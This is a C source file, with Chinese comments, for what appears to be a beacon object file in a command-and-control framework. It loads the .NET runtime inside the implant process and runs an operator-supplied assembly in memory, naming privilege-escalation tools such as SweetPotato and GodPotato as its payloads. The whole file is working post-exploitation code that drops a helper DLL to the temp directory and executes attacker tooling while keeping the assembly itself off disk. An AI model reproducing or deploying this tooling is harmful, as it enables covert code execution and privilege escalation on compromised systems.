// ============================================================================
// clr_run.c — 在信标进程里托管 CLR 并执行一个 .NET 程序集（SweetPotato / GodPotato…）
// ============================================================================
// 参数（ax.bof_pack("bytes,bytes,wstr", [runnerDll, assembly, args])）：
//   runnerDll —— ClrRunner.dll（托管侧助手，见 dotnet/ClrRunner）
//   assembly  —— 要执行的 .NET 程序集（byte[]）
//   args      —— 传给该程序集的命令行参数
//
// 流程：
//   1) 把 ClrRunner.dll 写到 %TEMP%\ClrRunner.dll（ExecuteInDefaultAppDomain 要路径）
//   2) mscoree!CLRCreateInstance → ICLRMetaHost
//   3) GetRuntime(L"v4.0.30319") → ICLRRuntimeInfo（vtable[3]）
//   4) ICLRRuntimeInfo::GetInterface(CLSID_CLRRuntimeHost, IID_ICLRRuntimeHost) → vtable[9]
//   5) ICLRRuntimeHost::Start → vtable[3]
//   6) ICLRRuntimeHost::ExecuteInDefaultAppDomain(
//          L"<ClrRunner.dll>", L"ClrRunner.Entry", L"Run",
//          L"<base64(assembly)>|<args>", &ret )            → vtable[11]
//   程序集本身用 Assembly.Load(byte[]) 全程内存，不落盘。
//
// IID/CLSID 与 vtable 索引取自本机
//   C:\Program Files (x86)\Windows Kits\NETFXSDK\4.8\Include\um\mscoree.h + metahost.h
// ============================================================================

#include <windows.h>

typedef struct {
    char* original;
    char* buffer;
    int   size;
    int   length;
} datap;

DECLSPEC_IMPORT void  BeaconDataParse(datap* parser, char* buffer, int size);
DECLSPEC_IMPORT char* BeaconDataExtract(datap* parser, int* size);
DECLSPEC_IMPORT void  BeaconPrintf(int type, const char* fmt, ...);

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR  0x0d

DECLSPEC_IMPORT HMODULE WINAPI KERNEL32$LoadLibraryA(LPCSTR);
DECLSPEC_IMPORT FARPROC WINAPI KERNEL32$GetProcAddress(HMODULE, LPCSTR);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$CreateFileA(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$WriteFile(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetEnvironmentVariableA(LPCSTR, LPSTR, DWORD);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);

/* ---------- GUID（手写 16 字节，不用 GUID 宏免得链接 INITGUID） ---------- */
typedef struct { unsigned long d1; unsigned short d2; unsigned short d3; unsigned char d4[8]; } MGUID;

static const MGUID kClsidMetaHost   = { 0x9280188d, 0x0e8e, 0x4867, { 0xb3,0x0c,0x7f,0xa8,0x38,0x84,0xe8,0xde } };
static const MGUID kIidMetaHost     = { 0xD332DB9E, 0xB9B3, 0x4125, { 0x82,0x07,0xA1,0x48,0x84,0xF5,0x32,0x16 } };
static const MGUID kIidRuntimeInfo  = { 0xBD39D1D2, 0xBA2F, 0x486a, { 0x89,0xB0,0xB4,0xB0,0xCB,0x46,0x68,0x91 } };
static const MGUID kClsidRuntimeHost= { 0x90F1A06E, 0x7712, 0x4762, { 0x86,0xB5,0x7A,0x5E,0xBA,0x6B,0xDB,0x02 } };
static const MGUID kIidRuntimeHost  = { 0x90F1A06C, 0x7712, 0x4762, { 0x86,0xB5,0x7A,0x5E,0xBA,0x6B,0xDB,0x02 } };

typedef struct { void** vtbl; } COBJ;
typedef HRESULT (STDAPICALLTYPE *pfnCLRCreateInstance)(const MGUID*, const MGUID*, void**);

/* ---------- base64 ---------- */
static const char kB64[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static int b64_len(int n) { return ((n + 2) / 3) * 4; }
static void b64_encode(const unsigned char* src, int n, char* out)
{
    int i = 0, o = 0;
    while (i + 2 < n) {
        unsigned v = (src[i] << 16) | (src[i + 1] << 8) | src[i + 2];
        out[o++] = kB64[(v >> 18) & 63]; out[o++] = kB64[(v >> 12) & 63];
        out[o++] = kB64[(v >> 6) & 63];  out[o++] = kB64[v & 63];
        i += 3;
    }
    if (i < n) {
        unsigned v = (src[i] << 16) | ((i + 1 < n ? src[i + 1] : 0) << 8);
        out[o++] = kB64[(v >> 18) & 63]; out[o++] = kB64[(v >> 12) & 63];
        out[o++] = (i + 1 < n) ? kB64[(v >> 6) & 63] : '=';
        out[o++] = '=';
    }
    out[o] = 0;
}

/* ---------- wide helpers ---------- */
static int wlen_of(const wchar_t* s) { int n = 0; while (s && s[n]) n++; return n; }

void go(char* args, int len)
{
    datap parser;
    BeaconDataParse(&parser, args, len);

    int rlen = 0, alen = 0, wlen = 2;
    char* runner = BeaconDataExtract(&parser, &rlen);
    char* asmpe  = BeaconDataExtract(&parser, &alen);
    char* wargs  = BeaconDataExtract(&parser, &wlen);

    if (!runner || rlen <= 0 || !asmpe || alen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "clr_run: bad args runner=%d asm=%d\n", rlen, alen);
        return;
    }

    /* 1) 把 ClrRunner.dll 写到 %TEMP% */
    char path[260];
    DWORD tn = KERNEL32$GetEnvironmentVariableA("TEMP", path, sizeof(path));
    if (tn == 0) {
        /* 兜底 */
        const char* def = "C:\\Windows\\Temp";
        int k = 0; while (def[k]) { path[k] = def[k]; k++; }
        path[k] = 0; tn = (DWORD)k;
    }
    {
        const char* suf = "\\ClrRunner.dll";
        int k = 0; while (path[k]) k++;
        for (int j = 0; suf[j]; j++) path[k++] = suf[j];
        path[k] = 0;
    }
    HANDLE hf = KERNEL32$CreateFileA(path, GENERIC_WRITE, FILE_SHARE_READ, NULL, CREATE_ALWAYS, 0, NULL);
    if (hf == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "clr_run: write runner failed (%lu) path=%s\n", KERNEL32$GetLastError(), path);
        return;
    }
    DWORD wrote = 0;
    KERNEL32$WriteFile(hf, runner, (DWORD)rlen, &wrote, NULL);
    KERNEL32$CloseHandle(hf);
    BeaconPrintf(CALLBACK_OUTPUT, "clr_run: runner -> %s (%lu bytes)\n", path, wrote);

    /* 2) 宽字符路径 */
    int pl = 0; while (path[pl]) pl++;
    wchar_t* wpath = (wchar_t*)KERNEL32$VirtualAlloc(NULL, (pl + 1) * 2, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    for (int i = 0; i <= pl; i++) wpath[i] = (wchar_t)(unsigned char)path[i];

    /* 3) 组装 "base64(assembly)|args" 的宽字符串 */
    int bl = b64_len(alen);
    int wl2 = 0; while (wargs && ((wchar_t*)wargs)[wl2] && wl2 < (wlen / 2)) wl2++;
    char* b64 = (char*)KERNEL32$VirtualAlloc(NULL, bl + 8, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    b64_encode((unsigned char*)asmpe, alen, b64);

    wchar_t* warg = (wchar_t*)KERNEL32$VirtualAlloc(NULL, (bl + 1 + wl2 + 4) * 2,
                                                   MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    int p = 0;
    for (int i = 0; i < bl; i++) warg[p++] = (wchar_t)(unsigned char)b64[i];
    warg[p++] = L'|';
    for (int i = 0; i < wl2; i++) warg[p++] = ((wchar_t*)wargs)[i];
    warg[p] = 0;

    /* 4) 托管 CLR */
    HMODULE hm = KERNEL32$LoadLibraryA("mscoree.dll");
    if (!hm) { BeaconPrintf(CALLBACK_ERROR, "clr_run: mscoree.dll load failed\n"); return; }
    pfnCLRCreateInstance create = (pfnCLRCreateInstance)KERNEL32$GetProcAddress(hm, "CLRCreateInstance");
    if (!create) { BeaconPrintf(CALLBACK_ERROR, "clr_run: CLRCreateInstance not found\n"); return; }

    COBJ* meta = NULL;
    HRESULT hr = create(&kClsidMetaHost, &kIidMetaHost, (void**)&meta);
    BeaconPrintf(CALLBACK_OUTPUT, "clr_run: CLRCreateInstance hr=0x%08lx\n", (unsigned long)hr);
    if (hr != 0 || !meta) return;

    typedef HRESULT (*pGetRuntime)(void*, LPCWSTR, const MGUID*, void**);
    pGetRuntime getRuntime = (pGetRuntime)meta->vtbl[3];
    COBJ* info = NULL;
    hr = getRuntime(meta, L"v4.0.30319", &kIidRuntimeInfo, (void**)&info);
    BeaconPrintf(CALLBACK_OUTPUT, "clr_run: GetRuntime(v4.0.30319) hr=0x%08lx info=%p\n", (unsigned long)hr, (void*)info);
    if (hr != 0 || !info) return;

    typedef HRESULT (*pGetInterface)(void*, const MGUID*, const MGUID*, void**);
    pGetInterface getInterface = (pGetInterface)info->vtbl[9];
    COBJ* host = NULL;
    hr = getInterface(info, &kClsidRuntimeHost, &kIidRuntimeHost, (void**)&host);
    BeaconPrintf(CALLBACK_OUTPUT, "clr_run: GetInterface(ICLRRuntimeHost) hr=0x%08lx host=%p\n", (unsigned long)hr, (void*)host);
    if (hr != 0 || !host) return;

    typedef HRESULT (*pStart)(void*);
    pStart start = (pStart)host->vtbl[3];
    hr = start(host);
    BeaconPrintf(CALLBACK_OUTPUT, "clr_run: Start hr=0x%08lx\n", (unsigned long)hr);
    if (hr != 0 && hr != (HRESULT)0x80004005 /*E_FAIL=已启动*/) {
        /* 有的环境下重复 Start 返回 S_FALSE 或 E_FAIL，继续试着执行 */
    }

    typedef HRESULT (*pExec)(void*, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, DWORD*);
    pExec exec = (pExec)host->vtbl[11];
    DWORD ret = 0xFFFFFFFF;
    hr = exec(host, wpath, L"ClrRunner.Entry", L"Run", warg, &ret);
    BeaconPrintf(CALLBACK_OUTPUT, "clr_run: ExecuteInDefaultAppDomain hr=0x%08lx ret=%lu\n",
                 (unsigned long)hr, (unsigned long)ret);
}

